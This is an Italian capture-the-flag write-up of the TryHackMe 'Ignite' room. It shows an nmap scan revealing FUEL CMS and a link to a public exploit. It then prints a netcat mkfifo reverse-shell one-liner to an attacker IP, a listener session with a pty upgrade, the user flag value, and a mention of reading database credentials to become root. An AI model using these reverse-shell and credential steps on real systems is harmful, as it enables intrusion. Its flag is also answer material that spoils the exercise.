# **IGNITE**
Una nuova Start-up ha alcumi problemi con il suo server-web.
https://tryhackme.com/room/ignite

# **TOPIC'S**
1. **Enumerazione della Rete**
2. **Enumerazione Web**
3. **Cattiva Configurazione della Sicurezza**
4. **Exploitation Upload**
5. **Password e Chiavi Salvate**

## **Recon**

### **Nmap Scan**
Comando eseguito:

```bash
sudo nmap -A -Pn -sS -sC -sV -O 10.10.61.59 -A (Aggressive Scan) -Pn (No Ping, utile quando il ping è bloccato da firewall o host non risponde a icmp)

kali@kali:~/CTFs/tryhackme/Ignite$ sudo nmap -A -Pn -sS -sC -sV -O 10.10.61.59
[sudo] password for kali:
Starting Nmap 7.80 ( https://nmap.org ) at 2020-10-14 09:40 CEST
Nmap scan report for 10.10.61.59
Host is up (0.040s latency).
Not shown: 999 closed ports
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
| http-robots.txt: 1 disallowed entry
|_/fuel/
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-title: Welcome to FUEL CMS
Aggressive OS guesses: Linux 3.10 - 3.13 (95%), ASUS RT-N56U WAP (Linux 3.4) (95%), Linux 3.16 (95%), Linux 3.1 (93%), Linux 3.2 (93%), AXIS 210A or 211 Network Camera (Linux 2.6.17) (92%), Linux 3.10 (92%), Linux 3.2 - 4.9 (92%), Linux 3.4 - 3.10 (92%), Linux 3.8 (92%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 2 hops

TRACEROUTE (using port 22/tcp)
HOP RTT      ADDRESS
1   36.60 ms 10.8.0.1
2   36.85 ms 10.10.61.59

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 23.39 seconds
```

https://www.exploit-db.com/exploits/47138
```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.8.106.222 9001 >/tmp/f
```
Questa riga permette di creare una reverse shell, invia l'output e l'input alla nostra macchina attaccante (shell molto grezza)

```bash
kali@kali:~/CTFs/tryhackme/Ignite$ nc -nlvp 9001
listening on [any] 9001 ...
connect to [10.8.106.222] from (UNKNOWN) [10.10.61.59] 35044
/bin/sh: 0: can't access tty; job control turned off
$ whoami
www-data
$ python -c 'import pty; pty.spawn("/bin/bash")'
www-data@ubuntu:/var/www/html$ cd /home
cd /home
www-data@ubuntu:/home$ ls
ls
www-data
www-data@ubuntu:/home$ cd www-data
cd www-data
www-data@ubuntu:/home/www-data$ ls
ls
flag.txt
www-data@ubuntu:/home/www-data$ cat flag.txt
cat flag.txt
6470e394cbf6dab6a91682cc8585059b
```
Ho avviato un listener con netcat sulla mia macchina (nc -nlvp 9001) in attesa della connessione dalla macchina target. Il target ha eseguito la reverse shell, connettendosi al mio listener e permettendomi di ottenere una shell limitata come utente www-data.
la linea di codice in cui si trova "python" mi permette di avere una shell più interattiva consentendomi di navigare nel filesystem. 
Navigando nel filesystem all' interno della directory config$ ho eseguito il comando cat database.php in cui ho trovato nome utente e password. 

IL GIOCO è FINITO su - root e siamo DENTRO come PROPRIETARI.



